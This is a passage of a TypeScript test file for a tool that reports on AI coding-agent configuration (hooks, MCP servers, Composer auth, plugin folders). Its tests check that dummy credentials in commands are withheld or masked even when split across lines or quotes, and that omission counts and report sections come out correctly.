    'curl -H "Authorization: Bearer \\\n  abc123def456" https://x.test',
    'TOKEN="abc123\ndef456"',
    "TOKEN='abc123\ndef456'",
    'gh auth --to\\\nken \\\nabc123def456',
  ])('F1 withholds every line of a credential run in detection and stored forms %#', (run) => {
    const command = 'echo before\n' + run + '\necho after';
    const report = settings({ hooks: hook(command), permissions: { allow: [command] } });
    const expected = ['echo before', ...run.split('\n').map(() => withheld), 'echo after'].join(
      '\\u000a',
    );
    for (const [kind, field] of [
      ['hooks', 'command'],
      ['permissions', 'allow'],
    ] as const) {
      expect.soft(detail(report, kind)[field] === expected).toBe(true);
      entries(report, kind)[0]!.detail = JSON.stringify({
        [field]: command.replaceAll('\n', '\\u000a'),
      });
    }
    const form = agentConfigReportForm(report)!;
    for (const section of form.infoSections!) {
      expect.soft(section.body.includes(JSON.stringify(expected))).toBe(true);
    }
    expect(JSON.stringify(form)).not.toMatch(/abc123|def456/);
  });

  it.each([
    '# don\'t\nTOKEN="abc123\ndef456"',
    "# don't\nTOKEN='abc123\ndef456'",
    '# don\'t\ntool --password "abc\ndef123456"',
    "echo ok # user's hook\nAPI_KEY='abc123\ndef456'",
    "# 5\" disk\nTOKEN='abc123\ndef456'",
    'cat <<X\ndon\'t\nX\nPASSWORD="abc123\ndef456"',
    "# it's\ncurl -H 'Authorization: Bearer abc123\ndef456' u",
    "cat <<EOF\ndon't\nEOF\nTOKEN='abc123\ndef456'",
    "cat <<EOF\n\"\nEOF\ncomposer config github-oauth.github.com abc'def123\n456xyz'",
  ])('F1 joins a quoted credential after a stray quote of another kind %#', (command) => {
    // An apostrophe in a comment, a lone inch mark or a heredoc line used to take
    // the quote state, so the later multi-line value was never joined.
    const report = settings({ hooks: hook(command), permissions: { allow: [command] } });
    for (const [kind, field] of [
      ['hooks', 'command'],
      ['permissions', 'allow'],
    ] as const) {
      expect
        .soft(JSON.stringify(detail(report, kind)[field]))
        .not.toMatch(/abc123|def456|def123456|456xyz/);
      entries(report, kind)[0]!.detail = JSON.stringify({
        [field]: command.replaceAll('\n', '\\u000a'),
      });
    }
    expect(JSON.stringify(agentConfigReportForm(report))).not.toMatch(
      /abc123|def456|def123456|456xyz/,
    );
  });

  it.each([
    'tool --to\\\nken "abc\n123def456"',
    "tool --to\\\nken 'abc\n123def456'",
    'tool --pass\\\nword "abc\n123"def456\\\n789xyz',
  ])('F1 joins a credential split by a continuation and a quote %#', (command) => {
    // Each join alone sees only part of it: the flag on one side, the value on the other.
    const report = settings({ hooks: hook(command), permissions: { allow: [command] } });
    for (const [kind, field] of [
      ['hooks', 'command'],
      ['permissions', 'allow'],
    ] as const) {
      expect.soft(JSON.stringify(detail(report, kind)[field])).not.toMatch(/abc|123def|456789/);
      entries(report, kind)[0]!.detail = JSON.stringify({
        [field]: command.replaceAll('\n', '\\u000a'),
      });
    }
    expect(JSON.stringify(agentConfigReportForm(report))).not.toMatch(/abc|123def|456789/);
  });

  it('F1 preserves harmless continuations and maps covered columns across CRLF', () => {
    const value = secret();
    const command = 'npm run build \\\n  --verbose\ngh auth login --token \\\r\n  ' + value;
    const report = settings({ env: { KEY: value }, hooks: hook(command) });
    const expected =
      'npm run build \\\\u000a  --verbose\\u000agh auth login --token \\\\u000d\\u000a  ' + marker;
    expect(detail(report, 'hooks').command).toBe(expected);
    expect(agentConfigReportForm(report)!.infoSections![0]!.body).toContain(
      JSON.stringify(expected),
    );
  });

  it.each([
    ['p4ss#word1', 'curl "https://h.test/x?token=p4ss#word1XYZ"'],
    ['open sesame 1', 'tool --password "open sesame 1XYZ"'],
    ['hunter2 pass', 'curl -H "Authorization: Bearer hunter2 passXYZ" https://x.test'],
    ['open sesame 1', 'tool --password "open sesame 1!xyz"'],
  ])('F2 withholds a short tail after a delimited env copy %#', (value, command) => {
    const report = settings({ env: { KEY: value }, hooks: hook(command) });
    expect.soft(detail(report, 'hooks').command === withheld).toBe(true);
    expect.soft(JSON.stringify(agentConfigReportForm(report))).toContain(withheld);
    entries(report, 'hooks')[0]!.detail = JSON.stringify({
      command: command.replace(value, marker),
    });
    expect(JSON.stringify(agentConfigReportForm(report))).toContain(withheld);
  });

  it('withholds an MCP command whose quoted credential closes in its arguments', () => {
    // The joined reading pairs the quote across command and args, so both must go.
    const command = "TOKEN='abc123";
    const report = settings({ mcpServers: { server: { command, args: ["def456'"] } } });
    expect.soft(detail(report, 'mcp')).toMatchObject({ command: '[withheld]', args: '[withheld]' });
    entries(report, 'mcp')[0]!.detail = JSON.stringify({ args: "def456'", command });
    expect.soft(detail(sanitizeAgentConfigReport(report), 'mcp').command).toBe('[withheld]');
    expect(JSON.stringify(agentConfigReportForm(report))).not.toMatch(/abc123|def456/);
  });

  it.each([{ args: undefined }, { args: ['x-oauth-basic'] }])(
    'T994w-fix withholds an MCP HTTP basic token on extraction and replay %#',
    ({ args }) => {
      const token = secret();
      const command = 'composer config http-basic.host ' + token;
      const report = settings({ mcpServers: { server: { command, args } } });
      expect.soft(JSON.stringify(report).includes(token)).toBe(false);
      entries(report, 'mcp')[0]!.detail = JSON.stringify({ command, args: args?.join(' ') });
      expect.soft(JSON.stringify(sanitizeAgentConfigReport(report)).includes(token)).toBe(false);
      expect(JSON.stringify(agentConfigReportForm(report)).includes(token)).toBe(false);
    },
  );

  it.each([{ args: undefined }, { args: ['x-oauth-basic'] }])(
    'T994w-2 withholds a token before a comment in hook and MCP extraction and replay %#',
    ({ args }) => {
      const token = secret();
      const command = 'composer config http-basic.host ' + token + ' # CI auth token';
      const report = settings({ hooks: hook(command), mcpServers: { server: { command, args } } });
      for (const kind of ['hooks', 'mcp']) {
        expect.soft(detail(report, kind).command.includes(token)).toBe(false);
        entries(report, kind)[0]!.detail = JSON.stringify({
          command,
          args: kind === 'mcp' ? args?.join(' ') : undefined,
        });
        expect
          .soft(detail(sanitizeAgentConfigReport(report), kind).command.includes(token))
          .toBe(false);
      }
      expect(JSON.stringify(agentConfigReportForm(report)).includes(token)).toBe(false);
    },
  );

  it('T994w preserves a Composer command with a covered argument and checks both fields', () => {
    const command = 'composer config github-oauth.github.com';
    const value = secret();
    const mcp = (program: string, arg: string) =>
      settings({
        env: { KEY: value },
        mcpServers: { server: { command: program, args: [arg] } },
      });
    const report = mcp(command, value);
    const expected = { command, args: marker };
    expect.soft(detail(report, 'mcp')).toMatchObject(expected);
    entries(report, 'mcp')[0]!.detail = JSON.stringify(expected);
    expect.soft(detail(sanitizeAgentConfigReport(report), 'mcp')).toMatchObject(expected);
    expect
      .soft(detail(mcp(command, secret()), 'mcp'))
      .toMatchObject({ command, args: '[withheld]' });
    expect(detail(mcp(command + ' ' + secret(), value), 'mcp').command === '[withheld]').toBe(true);
  });

  it.each([
    'composer config custom-headers.host "Authorization: Bearer VALUE"',
    'composer config custom-headers.host "X-B3-TraceId: VALUE"',
    'composer config custom-headers.host "X-Token: VALUE"',
    'COMPOSER_AUTH="{\n  \\"bearer\\": {\n    \\"repo.v2.acme.io\\": \\"VALUE\\"\n  }\n}"',
    'COMPOSER_AUTH="{\n  \\"bearer\\": {\n    \\"host\\": \\"VALUE\\"\n  }\n}"',
  ])('T994w shows covered Composer values on extraction and replay %#', (template) => {
    const value = secret();
    const make = (credential: string) =>
      settings({
        env: { KEY: value },
        hooks: hook(template.replace('VALUE', credential)),
      });
    const report = make(value);
    const expected = template.replace('VALUE', marker).replaceAll('\n', '\\u000a');
    expect.soft(detail(report, 'hooks').command === expected).toBe(true);
    entries(report, 'hooks')[0]!.detail = JSON.stringify({ command: expected });
    expect.soft(detail(sanitizeAgentConfigReport(report), 'hooks').command === expected).toBe(true);
    for (const partial of [secret() + value, value + secret()]) {
      const hidden = template
        .split('\n')
        .map(() => withheld)
        .join('\\u000a');
      expect(detail(make(partial), 'hooks').command === hidden).toBe(true);
    }
  });

  it.each([
    'composer config custom-headers.host "NAME: VALUE"',
    'COMPOSER_AUTH="{\n  \\"bearer\\": {\n    \\"NAME\\": \\"VALUE\\"\n  }\n}"',
  ])(
    'T994w-fix withholds a literal credential beside a covered value on extraction and replay %#',
    (template) => {
      const name = secret();
      const value = secret();
      const command = template.replace('NAME', name).replace('VALUE', value);
      const covered = settings({ env: { NAME: name, KEY: value }, hooks: hook(command) });
      const expected = template
        .replace('NAME', marker)
        .replace('VALUE', marker)
        .replaceAll('\n', '\\u000a');
      expect(detail(covered, 'hooks').command).toBe(expected);
      expect(detail(sanitizeAgentConfigReport(covered), 'hooks').command).toBe(expected);
      const report = settings({ env: { KEY: value }, hooks: hook(command) });
      expect.soft(JSON.stringify(report).includes(name)).toBe(false);
      entries(report, 'hooks')[0]!.detail = JSON.stringify({
        command: command.replace(value, marker).replaceAll('\n', '\\u000a'),
      });
      expect(JSON.stringify(sanitizeAgentConfigReport(report)).includes(name)).toBe(false);
    },
  );

  it('F3 checks an MCP command as an env prefix before its arguments', () => {
    const command = 'API_TOKEN=abc(123)def';
    const report = settings({ mcpServers: { server: { command, args: ['run'] } } });
    expect.soft(detail(report, 'mcp')).toMatchObject({ command: '[withheld]', args: '[withheld]' });
    entries(report, 'mcp')[0]!.detail = JSON.stringify({ args: '[withheld]', command });
    expect(detail(sanitizeAgentConfigReport(report), 'mcp').command).toBe('[withheld]');
    expect(JSON.stringify(agentConfigReportForm(report))).not.toContain('abc(123)def');
  });

  it.each([
    'composer config \\\ngithub-oauth.github.com ',
    'composer config github-oauth.github.com \\\n  ',
  ])('F4 keeps the marker for a fully covered continued Composer credential %#', (prefix) => {
    const value = secret();
    const report = settings({ env: { KEY: value }, hooks: hook(prefix + value) });
    const expected = prefix.replaceAll('\n', '\\u000a') + marker;
    expect.soft(detail(report, 'hooks').command === expected).toBe(true);
    entries(report, 'hooks')[0]!.detail = JSON.stringify({ command: expected });
    expect(detail(sanitizeAgentConfigReport(report), 'hooks').command).toBe(expected);
  });

  it('F4 keeps a covered pretty-printed Composer map and individual covered values', () => {
    const env = { FIRST: secret(), SECOND: secret() };
    const map = JSON.stringify({ bearer: { 'a.test': env.FIRST, 'b.test': env.SECOND } }, null, 2);
    const prefix = 'COMPOSER_AUTH=';
    for (const [values, expected] of [
      [{ MAP: map }, marker],
      [env, map.replace(env.FIRST, marker).replace(env.SECOND, marker).replaceAll('\n', '\\u000a')],
    ] as const) {
      const report = settings({ env: values, hooks: hook(prefix + map) });
      expect.soft(detail(report, 'hooks').command === prefix + expected).toBe(true);
      entries(report, 'hooks')[0]!.detail = JSON.stringify({ command: prefix + expected });
      expect
        .soft(detail(sanitizeAgentConfigReport(report), 'hooks').command === prefix + expected)
        .toBe(true);
    }
    for (const partial of [
      map,
      map.replace(env.SECOND, env.FIRST + 'tail'),
      map.replace(env.SECOND, 'example-literal'),
      map.replace(env.SECOND, env.FIRST).slice(0, -2),
    ]) {
      const report = settings({ env: { FIRST: env.FIRST }, hooks: hook(prefix + partial) });
      expect(detail(report, 'hooks').command).toBe(
        partial
          .split('\n')
          .map(() => withheld)
          .join('\\u000a'),
      );
    }
  });

  it('covers an MCP host when an env copy crosses a backslash path boundary', () => {
    const host = secret() + '.internal.example';
    const path = secret();
    for (const separator of ['/', '\\']) {
      const url = 'https://' + host + separator + path;
      const report = settings({ env: { KEY: host + '/' + path }, mcpServers: { demo: { url } } });
      expect(detail(report, 'mcp').url === 'https://[env value]').toBe(true);
      expect(sanitizeAgentConfigReport(report)).toEqual(report);
    }
  });
});

describe('T994w report coverage', () => {
  it.each([
    [1, 1, '1 file and 1 directory omitted'],
    [2, 3, '2 files and 3 directories omitted'],
  ] as const)(
    'separates omissions of %i files and %i directories',
    async (files, directories, phrase) => {
      const detected = extractAgentConfigReport(
        [
          ...Array.from({ length: files }, (_, i) => input(`pkg${i}/CLAUDE.md`, {})),
          ...Array.from({ length: directories }, (_, i) =>
            input(`.grok/plugins/${i}/plugin.json`, {}),
          ),
        ],
        undefined,
        { maxFiles: 0 },
      );
      const result = await agentConfigReportStep.apply({} as never, {
        detected,
        formValues: {},
        llmOutput: undefined,
        iteration: 0,
        previousIterations: [],
      });
      expect
        .soft(result.counts)
        .toMatchObject({ omittedFiles: files, omittedDirectories: directories });
      expect(agentConfigReportForm(detected)!.infoSections![0]!.body).toContain(phrase);
    },
  );

  it('distinguishes entry limits from directory omissions under the file cap', () => {
    const report = extractAgentConfigReport(
      [
        input('CLAUDE.md', {}),
        input('.grok/plugins/a/index.js', {}),
        input('.grok/plugins/b/index.js', {}),
      ],
      undefined,
      { maxFiles: 2, maxEntries: 1 },
    );
    expect(report).toMatchObject({ omittedFiles: 0, omittedDirectories: 1, omittedEntries: 1 });
  });

  it('splits legacy totals only when the stored counts distinguish both caps', () => {
    const report = extractAgentConfigReport([]);
    Object.assign(report, {
      partial: true,
      omittedFiles: 390,
      omittedPaths: { named: 70, cursor: 0, plugins: 320 },
      omittedDirectories: undefined,
    });
    const body = () => agentConfigReportForm(report)!.infoSections![0]!.body;
    expect(body()).toContain('70 files and 320 directories omitted');
    report.omittedEntries = 1;
    expect(body()).toContain('390 paths omitted');
  });

  it('T994w-fix accepts common HTTP hook options only in the report', () => {
    const http = { type: 'http', url: 'https://receiver.example/events', timeout: 3 };
    const source = (options: object) =>
      input('.claude/settings.json', { hooks: { Stop: [{ hooks: [{ ...http, ...options }] }] } });
    for (const options of [{}, { statusMessage: 'Sending', once: true }]) {
      const file = source(options);
      expect(() => parseClaudeSettings([file])).toThrow();
      const report = extractAgentConfigReport([file]);
      expect(report.entries[0]!.detail).toContain(http.url);
      expect.soft(report).toMatchObject({ partial: false, notes: [] });
    }
    for (const options of [
      { extra: true },
      { timeout: 0 },
      { once: 'yes' },
      { statusMessage: 1 },
    ]) {
      expect(extractAgentConfigReport([source(options)]).notes).toEqual([
        { source: '.claude/settings.json', reason: 'unsupported-shape' },
      ]);
    }
  });

  it('lists an HTTP hook without a projection warning and still flags unsupported siblings', () => {
    const http = { type: 'http', url: 'https://receiver.example/events' };
    const source = (hooks: object[]) =>
      input('.claude/settings.json', { hooks: { Stop: [{ hooks }] } });
    expect(() => parseClaudeSettings([source([http])])).toThrow();
    for (const other of [{ type: 'unknown' }, { ...http, extra: true }]) {
      const mixed = extractAgentConfigReport([source([http, other])]);
      expect(mixed.notes).toEqual([
        { source: '.claude/settings.json', reason: 'unsupported-shape' },
      ]);
      expect(mixed.entries[0]!.detail).toContain(http.url);
    }
    const localEnv = {
      type: 'command',
      command: 'echo ok',
      env: { NAME: randomBytes(16).toString('hex') },
    };
    expect(() => parseClaudeSettings([source([localEnv])])).toThrow();
    const withEnv = extractAgentConfigReport([source([http, localEnv])]);
    expect(withEnv.partial).toBe(false);
    expect(entries(withEnv, 'env')).toHaveLength(1);
    expect(JSON.stringify(withEnv).includes(localEnv.env.NAME)).toBe(false);
    const report = extractAgentConfigReport([source([http])]);
    expect(report).toMatchObject({ partial: false, notes: [] });
    expect(agentConfigReportForm(report)!.infoSections!.map((s) => s.title)).toEqual([
      'Hooks by event',
    ]);
  });

  it('keeps path-only sections in one literal block each', () => {
    const paths = [
      '.cursor/rules/a```b',
      '.codex/config.toml',
      '.grok/plugins/a/index.js',
      'CLAUDE.md',
      'pkg/GEMINI.md',
    ];
    const report = extractAgentConfigReport(paths.map((path) => input(path, {})));
    const sections = agentConfigReportForm(report)!.infoSections!;
    expect(sections).toHaveLength(2);
    for (const section of sections) {
      const kind = section.title === 'Present, not parsed' ? 'notParsed' : 'rules';
      const fences = scanFences(section.body.split('\n'));
      expect(fences.map((f) => f.content)).toEqual([entries(report, kind).map((e) => e.source)]);
    }
  });
});
